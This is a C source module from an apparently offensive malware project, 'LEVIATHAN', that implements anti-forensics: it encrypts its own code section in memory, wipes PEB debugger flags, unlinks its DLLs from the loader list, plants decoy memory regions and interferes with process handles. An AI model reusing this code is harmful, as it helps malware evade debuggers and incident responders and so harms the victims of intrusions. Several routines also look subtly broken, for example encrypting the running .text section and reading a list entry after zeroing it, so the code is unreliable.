/*
 * LEVIATHAN — MEMORY FORENSICS EVASION
 * PEB spoof, DLL hide, VAD spoof, working set clear, handle hide
 */

#include "../include/leviathan.h"

void mf_encrypt_memory(void) {
    HMODULE self = GetModuleHandleA(NULL);
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)self;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS*)((u8*)self + dos->e_lfanew);
    IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
    int i;

    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            u8 *text_base = (u8*)self + sec[i].VirtualAddress;
            u32 text_size = sec[i].Misc.VirtualSize;
            u8 key[32];
            int j;

            for (j = 0; j < 32; j++)
                key[j] = (u8)(__rdtsc() & 0xFF);

            DWORD old;
            VirtualProtect(text_base, text_size, PAGE_READWRITE, &old);
            for (j = 0; j < (int)text_size; j++)
                text_base[j] ^= key[j % 32];
            VirtualLock(text_base, text_size);
            VirtualProtect(text_base, text_size, PAGE_EXECUTE_READ, &old);
            break;
        }
    }
}

void mf_spoof_peb(void) {
    u8 *peb = (u8*)__readgsqword(0x60);
    if (!peb) return;

    DWORD old;
    VirtualProtect(peb, 0x1000, PAGE_READWRITE, &old);

    peb[2] = 0; /* BeingDebugged */
    *(u32*)(peb + 0xBC) = 0; /* NtGlobalFlag */
    *(u32*)(peb + 0xC0) = 0;
    *(u32*)(peb + 0xC4) = 0;

    {
        int i;
        for (i = 0; i < 16; i++)
            peb[0x10 + i] = 0;
    }

    u64 *params = (u64*)(peb + 0x20);
    *params = 0;

    VirtualProtect(peb, 0x1000, old, &old);
}

void mf_hide_dlls(void) {
    PPEB peb = (PPEB)__readgsqword(0x60);
    if (!peb) return;

    PPEB_LDR_DATA ldr = peb->Ldr;
    if (!ldr) return;

    PLIST_ENTRY head = &ldr->InMemoryOrderModuleList;
    PLIST_ENTRY entry = head->Flink;

    while (entry != head) {
        /* InMemoryOrderLinks points into LDR_DATA_TABLE_ENTRY.
           Use raw byte offsets to avoid SDK header structure mismatch. */
        char *dll = (char*)entry;
        /* BaseDllName (UNICODE_STRING) at +0x58 in _LDR_DATA_TABLE_ENTRY
           InMemoryOrderLinks is at +0x20, so offset = 0x38 */
        UNICODE_STRING *baseName = (UNICODE_STRING*)(dll + 0x38);

        if (baseName->Buffer) {
            char dllName[64];
            wcstombs(dllName, baseName->Buffer, 64);

            if (strstr(dllName, "lv_") || strstr(dllName, "leviathan")) {
                entry->Blink->Flink = entry->Flink;
                entry->Flink->Blink = entry->Blink;
                memset(dll, 0, sizeof(LDR_DATA_TABLE_ENTRY));
            }
        }
        entry = entry->Flink;
    }
}

void mf_spoof_vad(void) {
    u8 *addr = (u8*)VirtualAlloc((void*)0x20000000, 0x10000,
                                  MEM_COMMIT | MEM_RESERVE, PAGE_NOACCESS);
    if (!addr) return;

    MEMORY_BASIC_INFORMATION mbi;
    VirtualQuery(addr, &mbi, sizeof(mbi));

    VirtualFree(addr, 0, MEM_RELEASE);
    addr = (u8*)VirtualAlloc((void*)0x20000000, 0x10000,
                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    u32 i;
    for (i = 0; i < 0x10000; i++)
        addr[i] = (u8)(__rdtsc() & 0xFF);

    DWORD old;
    VirtualProtect(addr, 0x10000, PAGE_EXECUTE_READ, &old);
}

void mf_clear_working_set(void) {
    HANDLE hProcess = GetCurrentProcess();
    SetProcessWorkingSetSize(hProcess, (SIZE_T)-1, (SIZE_T)-1);
}

void mf_hide_handles(void) {
    /* Close protected handle entries to confuse forensic tools */
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe;
        pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            do {
                if (pe.th32ProcessID == GetCurrentProcessId()) continue;
                HANDLE h = OpenProcess(PROCESS_DUP_HANDLE, FALSE, pe.th32ProcessID);
                if (h) CloseHandle(h);
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }
}
